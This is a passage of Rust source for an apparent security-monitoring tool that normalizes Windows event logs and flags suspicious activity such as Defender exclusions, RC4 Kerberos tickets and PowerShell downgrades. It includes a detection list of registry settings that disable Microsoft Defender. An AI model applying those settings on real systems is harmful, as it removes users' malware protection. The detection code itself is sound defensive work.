                start_type: pe.val("StartType").or_else(|| pe.val("ServiceStartType")),
                exe: exe.clone(),
                account: pe.val("AccountName").or_else(|| pe.val("ServiceAccount")),
                ..Default::default()
            });
            set_field(ev, "service_type", pe.val("ServiceType"));
            if exe.as_deref().is_some_and(suspicious_command) {
                ev.severity = Severity::High;
                ev.tags.push("suspicious_service_path".into());
            }
            ev.message = format!("Service installed: {name} ({})", exe.unwrap_or_default());
        }
        Map::TaskSecurity => {
            ev.actor = subject(pe);
            let name = pe.val("TaskName");
            set_field(ev, "task_name", name.clone());
            let content = pe.val("TaskContent").or_else(|| pe.val("TaskContentNew"));
            if let Some((cmd, args)) = content.as_deref().and_then(task_exec) {
                if suspicious_command(&format!("{cmd} {}", args.clone().unwrap_or_default())) {
                    ev.severity = ev.severity.max(Severity::High);
                    ev.tags.push("suspicious_task_action".into());
                }
                set_field(ev, "task_command", Some(cmd));
                set_field(ev, "task_arguments", o.privacy.apply_cmdline(args));
            }
            let change = match pe.event_id {
                4700 => Some("enabled"),
                4701 => Some("disabled"),
                4702 => Some("updated"),
                _ => None,
            };
            set_field(ev, "change", change);
            ev.message = format!("Scheduled task {}: {}", ev.action.replace("task_", ""), name.unwrap_or_default());
        }
        Map::AuditPolicy => {
            ev.actor = subject(pe);
            set_field(ev, "subcategory_guid", pe.val("SubcategoryGuid"));
            set_field(ev, "audit_policy_changes", pe.val("AuditPolicyChanges"));
            ev.message = "System audit policy was changed".into();
        }
        Map::LogCleared => {
            let user = pe.val("SubjectUserName");
            ev.actor = Some(Actor {
                user: user.clone(),
                domain: pe.val("SubjectDomainName"),
                id: pe.val("SubjectUserSid"),
                session: pe.val("SubjectLogonId"),
                ..Default::default()
            });
            let ch = pe.val("Channel").unwrap_or_else(|| pe.channel.clone());
            set_field(ev, "cleared_channel", Some(ch.clone()));
            ev.message = format!("Event log '{ch}' was cleared by {}", user.unwrap_or_default());
        }
        Map::RegistryValue => {
            ev.actor = subject(pe);
            let op = pe.val("OperationType").unwrap_or_default();
            if op.contains("1906") {
                ev.action = "registry_delete".into();
            }
            let key = pe.val("ObjectName").map(|k| native_reg_path(&k)).unwrap_or_default();
            ev.registry = Some(RegistryInfo {
                key: key.clone(),
                value_name: pe.val("ObjectValueName"),
                value_type: pe.val("NewValueType").or_else(|| pe.val("OldValueType")),
                value_data: pe.val("NewValue").map(|v| cap(&v, o.max_value_len)),
                old_value_data: pe.val("OldValue").map(|v| cap(&v, o.max_value_len)),
            });
            ev.process = proc_basic(pe.val("ProcessName"), pid(pe, "ProcessId"));
            ev.message = format!(
                "Registry value {}\\{} {}",
                key,
                pe.val("ObjectValueName").unwrap_or_default(),
                if ev.action == "registry_delete" { "deleted" } else { "set" }
            );
        }
        Map::ObjectAccess => {
            ev.actor = subject(pe);
            ev.process = proc_basic(pe.val("ProcessName"), pid(pe, "ProcessId"));
            let ty = pe.val("ObjectType").unwrap_or_default();
            if let Some(name) = pe.val("ObjectName") {
                if ty.eq_ignore_ascii_case("Key") {
                    ev.category = EventCategory::Registry;
                    ev.registry = Some(RegistryInfo { key: native_reg_path(&name), ..Default::default() });
                } else {
                    ev.file = Some(FileInfo { path: name, ..Default::default() });
                }
            }
            set_field(ev, "accesses", pe.val("AccessList"));
            ev.message = format!(
                "Object {} by {}",
                if pe.event_id == 4660 { "deleted" } else { "accessed" },
                pe.val("ProcessName").unwrap_or_default()
            );
        }
        Map::ShareAccess => {
            ev.actor = subject(pe);
            ev.network = Some(NetworkInfo {
                direction: Some("inbound".into()),
                protocol: Some("smb".into()),
                src_ip: ip(pe, "IpAddress"),
                src_port: port(pe, "IpPort"),
                ..Default::default()
            });
            let share = pe.val("ShareName").unwrap_or_default();
            if let Some(rel) = pe.val("RelativeTargetName") {
                let base = pe.val("ShareLocalPath").unwrap_or_else(|| share.clone());
                ev.file = Some(FileInfo { path: format!("{}\\{}", base.trim_end_matches('\\'), rel), ..Default::default() });
            }
            ev.message = format!("Share {share} accessed from {}", pe.val("IpAddress").unwrap_or_default());
        }
        Map::Wfp => {
            let dir = match pe.val("Direction").as_deref() {
                Some(d) if d.contains("14592") => "inbound",
                Some(d) if d.contains("14593") => "outbound",
                _ => "unknown",
            };
            let proto = pe.val("Protocol").and_then(|p| p.parse::<u32>().ok()).map(proto_name);
            ev.network = Some(NetworkInfo {
                direction: Some(dir.into()),
                protocol: proto,
                src_ip: ip(pe, "SourceAddress"),
                src_port: port(pe, "SourcePort"),
                dst_ip: ip(pe, "DestAddress"),
                dst_port: port(pe, "DestPort"),
                ..Default::default()
            });
            ev.process = proc_basic(pe.val("Application"), pe.val("ProcessID").and_then(|p| num(&p)).map(|p| p as u32));
            ev.message = format!(
                "WFP {} {dir} connection {}:{} -> {}:{}",
                if pe.event_id == 5156 { "permitted" } else { "blocked" },
                pe.val("SourceAddress").unwrap_or_default(),
                pe.val("SourcePort").unwrap_or_default(),
                pe.val("DestAddress").unwrap_or_default(),
                pe.val("DestPort").unwrap_or_default()
            );
        }
        Map::FwRuleSecurity => {
            let change = match pe.event_id {
                4946 => "added",
                4947 => "modified",
                4948 => "deleted",
                4949 => "defaults_restored",
                _ => "setting_changed",
            };
            set_field(ev, "change", Some(change));
            set_field(ev, "rule_name", pe.val("RuleName"));
            set_field(ev, "rule_id", pe.val("RuleId"));
            ev.message = format!("Firewall rule {change}: {}", pe.val("RuleName").unwrap_or_default());
        }
        Map::Scm7036 => {
            let display = pe.idx(0).or_else(|| pe.val("param1")).unwrap_or_default();
            let state_text = pe.idx(1).or_else(|| pe.val("param2")).unwrap_or_default();
            let name = pe.binary.as_deref().and_then(binary_utf16).unwrap_or_else(|| display.clone());
            let state = scm_state(&state_text);
            ev.action = match state {
                Some("running") => "service_start",
                Some("stopped") => "service_stop",
                _ => "service_state_change",
            }
            .into();
            ev.service = Some(ServiceInfo {
                name: name.clone(),
                display_name: Some(display.clone()),
                state: state.map(str::to_string),
                ..Default::default()
            });
            set_field(ev, "state_text", Some(state_text.clone()));
            ev.message = format!("Service {display} entered state: {state_text}");
        }
        Map::Scm7040 => {
            let display = pe.val("param1").unwrap_or_default();
            let name = pe.val("param4").unwrap_or_else(|| display.clone());
            ev.service =
                Some(ServiceInfo { name, display_name: Some(display.clone()), start_type: pe.val("param3"), ..Default::default() });
            set_field(ev, "old_start_type", pe.val("param2"));
            set_field(ev, "new_start_type", pe.val("param3"));
            set_field(ev, "changed", Some(vec!["start_type"]));
            ev.message = format!(
                "Start type of service {display} changed from {} to {}",
                pe.val("param2").unwrap_or_default(),
                pe.val("param3").unwrap_or_default()
            );
        }
        Map::ScmFailure => {
            let display = pe.val("param1").unwrap_or_default();
            let name = pe.binary.as_deref().and_then(binary_utf16).unwrap_or_else(|| display.clone());
            ev.service =
                Some(ServiceInfo { name, display_name: Some(display.clone()), state: Some("failed".into()), ..Default::default() });
            set_field(ev, "failure_count", pe.val("param2"));
            ev.message = format!("Service {display} terminated unexpectedly");
        }
        Map::Boot => {
            if pe.event_id == 1074 {
                ev.actor = pe.val("param7").map(|u| Actor { user: Some(u), ..Default::default() });
                ev.process = pe.val("param1").map(|p| {
                    let exe = p.split(" (").next().unwrap_or(&p).to_string();
                    ProcessInfo { name: Some(basename(&exe)), exe: Some(exe), ..Default::default() }
                });
                set_field(ev, "reason", pe.val("param3"));
                set_field(ev, "reason_code", pe.val("param4"));
                set_field(ev, "shutdown_type", pe.val("param5"));
                set_field(ev, "comment", pe.val("param6"));
                ev.message = format!("Shutdown/restart initiated by {}", pe.val("param1").unwrap_or_default());
            } else {
                ev.message = match pe.event_id {
                    6005 => "Event log service started (system start)".to_string(),
                    6006 => "Event log service stopped (clean shutdown)".to_string(),
                    _ => format!(
                        "Previous system shutdown at {} {} was unexpected",
                        pe.idx(0).unwrap_or_default(),
                        pe.idx(1).unwrap_or_default()
                    ),
                };
            }
        }
        Map::PsScriptBlock => map_ps_scriptblock(pe, ev, o),
        Map::PsModule => map_ps_module(pe, ev, o),
        Map::PsClassic => map_ps_classic(pe, ev, o),
        Map::DefenderDetect => map_defender_detect(pe, ev),
        Map::DefenderConfig => {
            set_field(ev, "feature_name", pe.val("Feature Name"));
            set_field(ev, "old_value", pe.val("Old Value"));
            set_field(ev, "new_value", pe.val("New Value"));
            let newv = pe.val("New Value").unwrap_or_default().to_ascii_lowercase();
            if newv.contains("\\exclusions\\") {
                ev.severity = Severity::High;
                ev.tags.push("defender_exclusion".into());
            }
            if [
                "disablerealtimemonitoring = 0x1",
                "disableantispyware = 0x1",
                "disableantivirus = 0x1",
                "disablebehaviormonitoring = 0x1",
                "disableioavprotection = 0x1",
            ]
            .iter()
            .any(|p| newv.contains(p))
            {
                ev.severity = Severity::High;
                ev.tags.push("protection_tamper".into());
            }
            if pe.event_id == 5013 {
                ev.severity = ev.severity.max(Severity::Medium);
                ev.tags.push("tamper_protection_blocked".into());
            }
            ev.message = match pe.event_id {
                5001 => "Microsoft Defender real-time protection was disabled".to_string(),
                5010 => "Microsoft Defender scanning for malware and unwanted software was disabled".to_string(),
                5012 => "Microsoft Defender virus scanning was disabled".to_string(),
                5004 => format!(
                    "Microsoft Defender real-time protection feature configuration changed: {}",
                    pe.val("Feature Name").unwrap_or_default()
                ),
                5013 => "Tamper protection blocked a change to Microsoft Defender".to_string(),
                _ => format!("Microsoft Defender configuration changed: {}", pe.val("New Value").unwrap_or_default()),
            };
        }
        Map::DefenderUpdate => {
            set_field(ev, "error_code", pe.val("Error Code"));
            set_field(ev, "error_description", pe.val("Error Description"));
            ev.message = format!("Microsoft Defender update failed: {}", pe.val("Error Description").unwrap_or_default());
        }
        Map::TaskOp => {
            let name = pe.val("TaskName");
            set_field(ev, "task_name", name.clone());
            let user = pe.val("UserContext").or_else(|| pe.val("UserName"));
            ev.actor = user.map(|u| Actor { user: Some(u), ..Default::default() });
            if let Some(a) = pe.val("ActionName") {
                ev.process = Some(ProcessInfo { name: Some(basename(&a)), exe: Some(a), ..Default::default() });
            }
            set_field(ev, "result_code", pe.val("ResultCode"));
            set_field(ev, "task_instance_id", pe.val("TaskInstanceId"));
            ev.message = format!("Scheduled task {}: {}", ev.action.replace("task_", ""), name.unwrap_or_default());
        }
        Map::FwRule => {
            let change = match pe.event_id {
                2004 | 2097 => "added",
                2005 | 2099 => "modified",
                2033 => "all_deleted",
                _ => "deleted",
            };
            set_field(ev, "change", Some(change));
            set_field(ev, "rule_name", pe.val("RuleName"));
            set_field(ev, "rule_id", pe.val("RuleId"));
            let dir = match pe.val("Direction").as_deref() {
                Some("1") => Some("inbound"),
                Some("2") => Some("outbound"),
                _ => None,
            };
            let action = match pe.val("Action").as_deref() {
                Some("3") => Some("allow"),
                Some("2") => Some("block"),
                Some("4") => Some("allow_bypass"),
                _ => None,
            };
            set_field(ev, "rule_direction", dir);
            set_field(ev, "rule_action", action);
            if change == "added" && dir == Some("inbound") && action == Some("allow") {
                ev.severity = Severity::Medium;
            }
            if let Some(app) = pe.val("ApplicationPath") {
                ev.process = Some(ProcessInfo { name: Some(basename(&app)), exe: Some(app), ..Default::default() });
            }
            ev.actor = pe.val("ModifyingUser").map(|u| Actor { id: Some(u), ..Default::default() });
            set_field(ev, "modifying_application", pe.val("ModifyingApplication"));
            ev.message = format!("Firewall rule {change}: {}", pe.val("RuleName").unwrap_or_default());
        }
        Map::FwProfile => {
            ev.actor = pe.val("ModifyingUser").map(|u| Actor { id: Some(u), ..Default::default() });
            set_field(ev, "profile", pe.val("ProfileChanged"));
            ev.message = format!("Windows Firewall setting changed in profile {}", pe.val("ProfileChanged").unwrap_or_default());
        }
        Map::AppError => map_app_error(pe, ev),
        Map::LsmSession => {
            let user = pe.val("User");
            let addr = pe.val("Address");
            let src_ip = addr.as_deref().filter(|a| a.parse::<std::net::IpAddr>().is_ok()).map(str::to_string);
            ev.auth = Some(AuthInfo {
                user: user.clone(),
                service: Some(if src_ip.is_some() { "rdp" } else { "console" }.into()),
                src_ip,
                ..Default::default()
            });
            ev.actor = Some(Actor { user: user.clone(), session: pe.val("SessionID"), ..Default::default() });
            let change = match pe.event_id {
                21 => "logon",
                25 => "reconnected",
                23 => "logoff",
                _ => "disconnected",
            };
            set_field(ev, "change", Some(change));
            ev.message = format!("Session {} {change}: {}", pe.val("SessionID").unwrap_or_default(), user.unwrap_or_default());
        }
        Map::DnsClient => {
            let q = pe.val("QueryName");
            ev.network = Some(NetworkInfo {
                protocol: Some("dns".into()),
                dns_query: q.clone(),
                dns_answers: pe.val("QueryResults").map(|r| dns_answers(&r)),
                ..Default::default()
            });
            ev.process = pe.process_id.map(|p| ProcessInfo { pid: Some(p), ..Default::default() });
            set_field(ev, "query_type", pe.val("QueryType"));
            set_field(ev, "query_status", pe.val("QueryStatus"));
            ev.message = format!("DNS query {}", q.unwrap_or_default());
        }
        Map::SysmonProcess => {
            let exe = pe.val("Image");
            ev.process = Some(ProcessInfo {
                pid: pid(pe, "ProcessId"),
                ppid: pid(pe, "ParentProcessId"),
                name: exe.as_deref().map(basename),
                exe: exe.clone(),
                cmdline: o.privacy.apply_cmdline(pe.val("CommandLine")),
                cwd: pe.val("CurrentDirectory"),
                user: pe.val("User"),
                parent_name: pe.val("ParentImage").map(|p| basename(&p)),
                parent_exe: pe.val("ParentImage"),
                parent_cmdline: o.privacy.apply_cmdline(pe.val("ParentCommandLine")),
                sha256: pe.val("Hashes").and_then(|h| sysmon_hash(&h, "SHA256")),
                integrity: pe.val("IntegrityLevel").map(|s| s.to_lowercase()),
                ..Default::default()
            });
            ev.message = format!("Process {}: {}", if pe.event_id == 1 { "started" } else { "terminated" }, exe.unwrap_or_default());
        }
        Map::SysmonNetwork => {
            let outbound = pe.val("Initiated").is_some_and(|v| v.eq_ignore_ascii_case("true"));
            ev.network = Some(NetworkInfo {
                direction: Some(if outbound { "outbound" } else { "inbound" }.into()),
                protocol: pe.val("Protocol"),
                src_ip: ip(pe, "SourceIp"),
                src_port: port(pe, "SourcePort"),
                dst_ip: ip(pe, "DestinationIp"),
                dst_port: port(pe, "DestinationPort"),
                dst_host: pe.val("DestinationHostname"),
                ..Default::default()
            });
            ev.process = proc_basic(pe.val("Image"), pid(pe, "ProcessId"));
            ev.message = format!(
                "Network connection {} -> {}:{}",
                pe.val("Image").unwrap_or_default(),
                pe.val("DestinationIp").unwrap_or_default(),
                pe.val("DestinationPort").unwrap_or_default()
            );
        }
        Map::SysmonFile => {
            let path = pe.val("TargetFilename").unwrap_or_default();
            ev.file =
                Some(FileInfo { executable: Some(crate::filesystem::is_executable_path(&path)), path: path.clone(), ..Default::default() });
            ev.process = proc_basic(pe.val("Image"), pid(pe, "ProcessId"));
            ev.message = format!("File {}: {path}", if pe.event_id == 11 { "created" } else { "deleted" });
        }
        Map::SysmonRegistry => {
            let ty = pe.val("EventType").unwrap_or_default();
            let target = pe.val("TargetObject").unwrap_or_default();
            if ty.eq_ignore_ascii_case("CreateKey") {
                ev.action = "registry_key_create".into();
                ev.registry = Some(RegistryInfo { key: native_reg_path(&target), ..Default::default() });
            } else if ty.eq_ignore_ascii_case("DeleteKey") {
                ev.action = "registry_delete".into();
                ev.registry = Some(RegistryInfo { key: native_reg_path(&target), ..Default::default() });
            } else {
                if ty.eq_ignore_ascii_case("DeleteValue") {
                    ev.action = "registry_delete".into();
                }
                let (k, v) = target.rsplit_once('\\').unwrap_or((&target, ""));
                ev.registry = Some(RegistryInfo {
                    key: native_reg_path(k),
                    value_name: Some(v.to_string()),
                    value_data: pe.val("Details"),
                    ..Default::default()
                });
            }
            ev.process = proc_basic(pe.val("Image"), pid(pe, "ProcessId"));
            ev.message = format!("Registry {ty}: {target}");
        }
        Map::SysmonDns => {
            ev.network = Some(NetworkInfo {
                protocol: Some("dns".into()),
                dns_query: pe.val("QueryName"),
                dns_answers: pe.val("QueryResults").map(|r| dns_answers(&r)),
                ..Default::default()
            });
            ev.process = proc_basic(pe.val("Image"), pid(pe, "ProcessId"));
            ev.message = format!("DNS query {}", pe.val("QueryName").unwrap_or_default());
        }
    }
}

fn proc_basic(exe: Option<String>, pid: Option<u32>) -> Option<ProcessInfo> {
    if exe.is_none() && pid.is_none() {
        return None;
    }
    Some(ProcessInfo { pid, name: exe.as_deref().map(basename), exe, ..Default::default() })
}

fn proto_name(p: u32) -> String {
    match p {
        1 => "icmp".into(),
        6 => "tcp".into(),
        17 => "udp".into(),
        58 => "icmpv6".into(),
        n => n.to_string(),
    }
}

fn sysmon_hash(hashes: &str, algo: &str) -> Option<String> {
    hashes.split(',').find_map(|h| {
        let (a, v) = h.split_once('=')?;
        a.trim().eq_ignore_ascii_case(algo).then(|| v.trim().to_ascii_lowercase())
    })
}

/// DNS client `QueryResults` (`type: 5 x.example;::ffff:1.2.3.4;`) → answers.
pub(crate) fn dns_answers(r: &str) -> Vec<String> {
    r.split(';')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| {
            let s = match s.strip_prefix("type:") {
                Some(rest) => rest.trim().split_once(' ').map(|x| x.1).unwrap_or(rest).trim(),
                None => s,
            };
            s.strip_prefix("::ffff:").unwrap_or(s).to_string()
        })
        .collect()
}

fn map_logon(pe: &ParsedEvent, ev: &mut Event) {
    let failed = pe.event_id == 4625;
    let lt = pe.val("LogonType");
    let method = pe.val("AuthenticationPackageName").map(|m| m.to_ascii_lowercase());
    ev.actor = subject(pe);
    ev.auth = Some(AuthInfo {
        user: pe.val("TargetUserName"),
        domain: pe.val("TargetDomainName"),
        method: method.clone(),
        service: pe.val("LogonProcessName"),
        logon_type: lt.clone(),
        src_ip: ip(pe, "IpAddress"),
        src_port: port(pe, "IpPort"),
        src_host: pe.val("WorkstationName"),
        reason: if failed { failure_reason(pe) } else { None },
        ..Default::default()
    });
    if let Some(name) = lt.as_deref().and_then(logon_type_name) {
        ev.fields.insert("logon_type_name".into(), Value::from(name));
        if name == "remote_interactive" {
            ev.tags.push("rdp".into());
        }
    }
    set_field(ev, "target_logon_id", pe.val("TargetLogonId"));
    set_field(ev, "target_sid", pe.val("TargetUserSid"));
    if let Some(e) = pe.val("ElevatedToken") {
        ev.fields.insert("elevated_token".into(), Value::from(e.contains("1842")));
    }
    ev.process = proc_basic(pe.val("ProcessName"), pid(pe, "ProcessId"));
    let who = join_user(pe.val("TargetDomainName"), pe.val("TargetUserName")).unwrap_or_default();
    let from = pe.val("IpAddress").map(|i| format!(" from {i}")).unwrap_or_default();
    ev.message = if failed {
        format!(
            "Failed logon for {who}{from} (type {}): {}",
            lt.unwrap_or_default(),
            ev.auth.as_ref().and_then(|a| a.reason.clone()).unwrap_or_default()
        )
    } else {
        format!("Successful logon of {who}{from} (type {})", lt.unwrap_or_default())
    };
}

fn map_kerberos(pe: &ParsedEvent, ev: &mut Event) {
    let status = pe.val("Status").and_then(|s| num(&s)).unwrap_or(0);
    let ok = status == 0 && pe.event_id != 4771;
    if !ok {
        ev.outcome = Outcome::Failure;
        ev.severity = ev.severity.max(Severity::Low);
        if pe.event_id == 4768 {
            ev.action = "login_failed".into();
        }
    }
    let reason = (!ok).then(|| match kerberos_reason(status) {
        Some(r) => format!("{r} (0x{status:X})"),
        None => format!("status 0x{status:X}"),
    });
    ev.auth = Some(AuthInfo {
        user: pe.val("TargetUserName"),
        domain: pe.val("TargetDomainName"),
        method: Some("kerberos".into()),
        src_ip: ip(pe, "IpAddress"),
        src_port: port(pe, "IpPort"),
        reason,
        ..Default::default()
    });
    let op = match pe.event_id {
        4768 => "tgt_request",
        4769 => "service_ticket_request",
        _ => "pre_authentication",
    };
    set_field(ev, "kerberos_op", Some(op));
    set_field(ev, "service_name", pe.val("ServiceName"));
    if let Some(enc) = pe.val("TicketEncryptionType") {
        if num(&enc) == Some(0x17) || num(&enc) == Some(0x18) {
            ev.tags.push("kerberos_rc4".into());
        }
        ev.fields.insert("ticket_encryption_type".into(), Value::from(enc));
    }
    ev.message = format!(
        "Kerberos {op} for {} from {}: {}",
        pe.val("TargetUserName").unwrap_or_default(),
        pe.val("IpAddress").unwrap_or_default(),
        if ok { "success".to_string() } else { format!("failure 0x{status:X}") }
    );
}

fn map_proc_start(pe: &ParsedEvent, ev: &mut Event, o: &NormalizeOptions) {
    ev.actor = subject(pe);
    let exe = pe.val("NewProcessName");
    let user = join_user(pe.val("TargetDomainName"), pe.val("TargetUserName"))
        .or_else(|| join_user(pe.val("SubjectDomainName"), pe.val("SubjectUserName")));
    let elevated = pe.val("TokenElevationType").map(|t| t.contains("1937"));
    ev.process = Some(ProcessInfo {
        pid: pid(pe, "NewProcessId"),
        ppid: pid(pe, "ProcessId"),
        name: exe.as_deref().map(basename),
        exe: exe.clone(),
        cmdline: o.privacy.apply_cmdline(pe.val("CommandLine")),
        user,
        parent_name: pe.val("ParentProcessName").map(|p| basename(&p)),
        parent_exe: pe.val("ParentProcessName"),
        integrity: pe.val("MandatoryLabel").map(|s| integrity_label(&s)),
        elevated,
        ..Default::default()
    });
    if pe.val("CommandLine").is_none() {
        ev.fields.insert("cmdline_audited".into(), Value::from(false));
    }
    ev.message = format!("Process created: {}", exe.unwrap_or_default());
}

fn map_user_account(pe: &ParsedEvent, ev: &mut Event) {
    ev.actor = subject(pe);
    let target = pe.val("TargetUserName");
    set_field(ev, "target_user", target.clone());
    set_field(ev, "target_domain", pe.val("TargetDomainName"));
    set_field(ev, "target_sid", pe.val("TargetSid"));
    set_field(ev, "sam_account_name", pe.val("SamAccountName"));
    set_field(ev, "user_account_control", pe.val("UserAccountControl"));
    let change = match pe.event_id {
        4722 => Some("enabled"),
        4725 => Some("disabled"),
        4738 => Some("changed"),
        4767 => Some("unlocked"),
        4723 => Some("password_change_attempt"),
        4724 => Some("password_reset"),
        _ => None,
    };
    set_field(ev, "change", change);
    if pe.event_id == 4740 {
        ev.auth = Some(AuthInfo { user: target.clone(), src_host: pe.val("TargetDomainName"), ..Default::default() });
    }
    let verb = match pe.event_id {
        4720 => "created".to_string(),
        4726 => "deleted".to_string(),
        4740 => "locked out".to_string(),
        _ => change.unwrap_or("changed").replace('_', " "),
    };
    ev.message = format!("User account {}: {verb}", target.unwrap_or_default());
}

fn map_ps_scriptblock(pe: &ParsedEvent, ev: &mut Event, o: &NormalizeOptions) {
    let text = pe.get("ScriptBlockText").unwrap_or_default();
    let ind = script_indicators(text);
    let flagged = pe.level == 3;
    ev.severity = indicator_severity(&ind, if flagged { Severity::Medium } else { Severity::Info });
    if flagged {
        ev.tags.push("powershell_flagged_suspicious".into());
    }
    ev.tags.extend(ind.iter().map(|s| s.to_string()));
    set_field(ev, "script_block_id", pe.val("ScriptBlockId"));
    set_field(ev, "script_path", pe.val("Path"));
    set_field(ev, "message_number", pe.val("MessageNumber"));
    set_field(ev, "message_total", pe.val("MessageTotal"));
    ev.fields.insert("script_length".into(), Value::from(text.chars().count()));
    let limit = o.max_script_len.min(o.privacy.max_field_len);
    match o.privacy.apply_cmdline(Some(text.to_string())) {
        Some(t) => {
            ev.fields.insert("script_text".into(), Value::from(cap(&t, limit)));
        }
        None => {
            ev.fields.insert("script_text_omitted".into(), Value::from(true));
        }
    }
    ev.process = pe.process_id.map(|p| ProcessInfo { pid: Some(p), ..Default::default() });
    ev.actor = pe.user_sid.clone().map(|s| Actor { id: Some(s), ..Default::default() });
    ev.message = format!(
        "PowerShell script block executed{}{}",
        pe.val("Path").map(|p| format!(" ({p})")).unwrap_or_default(),
        if ind.is_empty() { String::new() } else { format!(" — indicators: {}", ind.join(", ")) }
    );
}

fn map_ps_module(pe: &ParsedEvent, ev: &mut Event, o: &NormalizeOptions) {
    let ctx = kv_lines(pe.get("ContextInfo").unwrap_or_default());
    let host_app = kv_get(&ctx, "Host Application").map(str::to_string);
    let payload = pe.get("Payload").unwrap_or_default().to_string();
    let ind = script_indicators(&format!("{} {}", host_app.clone().unwrap_or_default(), payload));
    ev.severity = indicator_severity(&ind, Severity::Info);
    ev.tags.extend(ind.iter().map(|s| s.to_string()));
    ev.process = Some(ProcessInfo {
        pid: pe.process_id,
        cmdline: o.privacy.apply_cmdline(host_app),
        user: kv_get(&ctx, "User").map(str::to_string),
        ..Default::default()
    });
    set_field(ev, "command_name", kv_get(&ctx, "Command Name"));
    set_field(ev, "command_type", kv_get(&ctx, "Command Type"));
    set_field(ev, "script_path", kv_get(&ctx, "Script Name"));
    set_field(ev, "host_name", kv_get(&ctx, "Host Name"));
    let limit = o.max_script_len.min(o.privacy.max_field_len);
    match o.privacy.apply_cmdline(Some(payload)) {
        Some(p) => {
            ev.fields.insert("payload".into(), Value::from(cap(&p, limit)));
        }
        None => {
            ev.fields.insert("payload_omitted".into(), Value::from(true));
        }
    }
    ev.message = format!("PowerShell module logging: {}", kv_get(&ctx, "Command Name").unwrap_or("command"));
}

fn map_ps_classic(pe: &ParsedEvent, ev: &mut Event, o: &NormalizeOptions) {
    let details = pe.data.iter().map(|(_, v)| v.as_str()).find(|v| v.contains("HostApplication=")).unwrap_or_default();
    let kv = kv_lines(details);
    let host_app = kv_get(&kv, "HostApplication").map(str::to_string);
    let ind = host_app.as_deref().map(script_indicators).unwrap_or_default();
    ev.severity = indicator_severity(&ind, Severity::Info);
    ev.tags.extend(ind.iter().map(|s| s.to_string()));
    ev.process = Some(ProcessInfo {
        name: host_app.as_deref().and_then(|h| h.split_whitespace().next()).map(|e| basename(e.trim_matches('"'))),
        cmdline: o.privacy.apply_cmdline(host_app),
        ..Default::default()
    });
    set_field(ev, "host_name", kv_get(&kv, "HostName"));
    set_field(ev, "host_version", kv_get(&kv, "HostVersion"));
    set_field(ev, "engine_version", kv_get(&kv, "EngineVersion"));
    set_field(ev, "runspace_id", kv_get(&kv, "RunspaceId"));
    set_field(ev, "provider_name", kv_get(&kv, "ProviderName"));
    if let Some(v) = kv_get(&kv, "EngineVersion")
        && v.starts_with("2.")
    {
        ev.tags.push("powershell_v2_downgrade".into());
        ev.severity = ev.severity.max(Severity::Medium);
    }
    set_field(ev, "new_state", pe.idx(0));
    set_field(ev, "previous_state", pe.idx(1));
    ev.message = match pe.event_id {
        400 => format!("PowerShell engine started (host {})", kv_get(&kv, "HostName").unwrap_or_default()),
        403 => "PowerShell engine stopped".to_string(),
        _ => format!("PowerShell provider {} started", kv_get(&kv, "ProviderName").unwrap_or_default()),
    };
}

fn map_defender_detect(pe: &ParsedEvent, ev: &mut Event) {
    let threat = pe.val("Threat Name");
    set_field(ev, "threat_name", threat.clone());
    set_field(ev, "threat_id", pe.val("Threat ID"));
    set_field(ev, "threat_severity", pe.val("Severity Name"));
    set_field(ev, "threat_category", pe.val("Category Name"));
    set_field(ev, "action_name", pe.val("Action Name"));
    set_field(ev, "detection_source", pe.val("Source Name"));
    set_field(ev, "origin", pe.val("Origin Name"));
    set_field(ev, "detection_id", pe.val("Detection ID"));
    set_field(ev, "error_description", pe.val("Error Description"));
    if let Some(p) = pe.val("Path") {
        let first = p.split(';').next().unwrap_or(&p);
        let path = first.split_once(":_").map(|x| x.1).unwrap_or(first).to_string();
        ev.file = Some(FileInfo { executable: Some(crate::filesystem::is_executable_path(&path)), path, ..Default::default() });
    }
    if let Some(pn) = pe.val("Process Name").filter(|p| !p.eq_ignore_ascii_case("unknown")) {
        ev.process = Some(ProcessInfo { name: Some(basename(&pn)), exe: Some(pn), ..Default::default() });
    }
    ev.actor = pe.val("Detection User").map(|u| Actor { user: Some(u), ..Default::default() });
    ev.message = match pe.event_id {
        1116 | 1006 | 1015 => format!("Microsoft Defender detected {}", threat.unwrap_or_default()),
        1008 | 1118 | 1119 => format!("Microsoft Defender failed to act on {}", threat.unwrap_or_default()),
        _ => format!("Microsoft Defender took action on {}: {}", threat.unwrap_or_default(), pe.val("Action Name").unwrap_or_default()),
    };
}

fn map_app_error(pe: &ParsedEvent, ev: &mut Event) {
    let named = pe.data.iter().any(|(n, _)| n.is_some());
    let g = |name: &str, i: usize| if named { pe.val(name) } else { pe.idx(i) };
    match pe.event_id {
        1000 => {
            let exe = g("AppPath", 10).or_else(|| g("AppName", 0));
            ev.process = Some(ProcessInfo {
                pid: g("ProcessId", 8).and_then(|p| u32::from_str_radix(p.trim_start_matches("0x"), 16).ok()),
                name: g("AppName", 0),
                exe,
                ..Default::default()
            });
            set_field(ev, "app_version", g("AppVersion", 1));
            set_field(ev, "faulting_module", g("ModuleName", 3));
            set_field(ev, "exception_code", g("ExceptionCode", 6));
            set_field(ev, "fault_offset", g("FaultingOffset", 7));
            set_field(ev, "report_id", g("ReportId", 12));
            ev.message = format!(
                "Application crash: {} (module {}, exception 0x{})",
                g("AppName", 0).unwrap_or_default(),
                g("ModuleName", 3).unwrap_or_default(),
                g("ExceptionCode", 6).unwrap_or_default()
            );
        }
        1002 => {
            ev.process = Some(ProcessInfo {
                pid: g("ProcessID", 2).and_then(|p| u32::from_str_radix(p.trim_start_matches("0x"), 16).ok()),
                name: g("AppName", 0),
                exe: g("AppPath", 5),
                ..Default::default()
            });
            set_field(ev, "app_version", g("AppVersion", 1));
            set_field(ev, "hang_type", g("HangType", 9));
            set_field(ev, "report_id", g("ReportId", 6));
            ev.message = format!("Application hang: {}", g("AppName", 0).unwrap_or_default());
        }
        _ => {
            set_field(ev, "bucket", g("Bucket", 0));
            set_field(ev, "wer_event_type", g("EventType", 2));
            ev.message = format!("Windows Error Reporting: {}", g("EventName", 2).unwrap_or_default());
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::eventlog::xml::parse_event_xml;

    fn norm(xml: &str) -> Event {
        let pe = parse_event_xml(xml).expect("fixture parses");
        normalize(&pe, &NormalizeOptions::default(), None, Some(xml))
    }

    macro_rules! fx {
        ($name:expr) => {
            include_str!(concat!("../../tests/fixtures/eventlog/", $name, ".xml"))
        };
    }

    #[test]
    fn table_has_no_duplicate_keys() {
        for (i, a) in RULES.iter().enumerate() {
